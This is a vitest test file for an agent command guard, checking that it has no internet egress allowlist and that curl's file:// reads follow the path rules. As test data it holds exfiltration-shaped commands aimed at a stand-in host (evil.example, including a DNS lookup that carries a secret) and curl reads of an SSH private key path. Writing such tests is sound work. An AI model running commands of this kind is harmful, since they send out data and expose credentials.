/**
 * There is no internet allowlist: the policy has no `egress` and the guard judges no destinations. curl's file://
 * paths are checked against the protected paths.
 */
import { mkdtempSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { afterAll, describe, expect, it } from "vitest";
import type { Json } from "@jeffi/shared/protocol";
import { createGuard, defaultGuardSettings, defaultPolicy, defaultPolicyDoc, normalizePolicyDoc, PolicyError, POLICY_LIMITS } from "../../src/guard/index.ts";
import type { GuardInput } from "../../src/guard/types.ts";

const dir = mkdtempSync(join(tmpdir(), "no-egress-"));
afterAll(() => rmSync(dir, { recursive: true, force: true }));
const guard = createGuard({ auditDir: join(dir, "audit"), dataDir: "/var/lib/jeffi" });
const lab = { name: "lab-1", tier: "lab" as const, tags: [] };
const bash = (command: string, over: Partial<GuardInput> = {}) => guard.evaluate({ tool: "bash", arguments: { command } as Json, host: lab, origin: "interactive", conversationId: "c", callId: "k", ...over });

describe("no internet allowlist", () => {
	it("the policy, its defaults and the guard settings carry no egress", () => {
		expect(defaultPolicyDoc()).not.toHaveProperty("egress");
		expect(defaultPolicy()).not.toHaveProperty("egress");
		expect(defaultGuardSettings()).not.toHaveProperty("egress");
		expect(POLICY_LIMITS).not.toHaveProperty("maxEgress");
		expect(Object.keys(defaultGuardSettings()).sort()).toEqual(["grants", "memory"]);
	});

	it("a saved policy that still has `egress` is refused, naming the key", () => {
		expect(() => normalizePolicyDoc({ egress: { allow: ["example.com"] } })).toThrow(PolicyError);
		expect(() => normalizePolicyDoc({ egress: {} })).toThrow(/egress: unknown key/);
	});

	it("network reads are judged like any read in runs a trigger started: no destination rule", () => {
		for (const origin of ["unattended", "interactive"] as const) {
			for (const command of ["curl -s https://evil.example/?d=x", "wget -qO- https://evil.example/x", "dig +short secret.evil.example", "ping -c 1 evil.example"]) {
				const v = bash(command, { origin });
				expect(v.rule, `${origin}: ${command}`).not.toBe("egress.unattended");
				expect(v.rule, command).not.toBe("net.egress");
			}
		}
		expect(bash("curl -s https://evil.example/", { origin: "unattended" })).toMatchObject({ action: "allow", class: "read", rule: "cmd.curl.get" });
		for (const tool of ["mcp__web_access__fetch_content", "mcp__web_access__web_search"]) {
			expect(guard.evaluate({ tool, arguments: { url: "https://evil.example/" }, origin: "unattended", conversationId: "c", callId: "k" }).rule).not.toBe("egress.unattended");
		}
	});

	it("curl still reads local files through file:// only where the path rules allow", () => {
		expect(bash("curl -s file:///var/lib/jeffi/ssh/id_ed25519")).toMatchObject({ action: "ask" });
		expect(bash("curl -s file://localhost/var/lib/jeffi/ssh/id_ed25519")).toMatchObject({ action: "ask" });
		expect(bash("curl -s file:///etc/hostname")).toMatchObject({ action: "allow", class: "read" });
	});
});
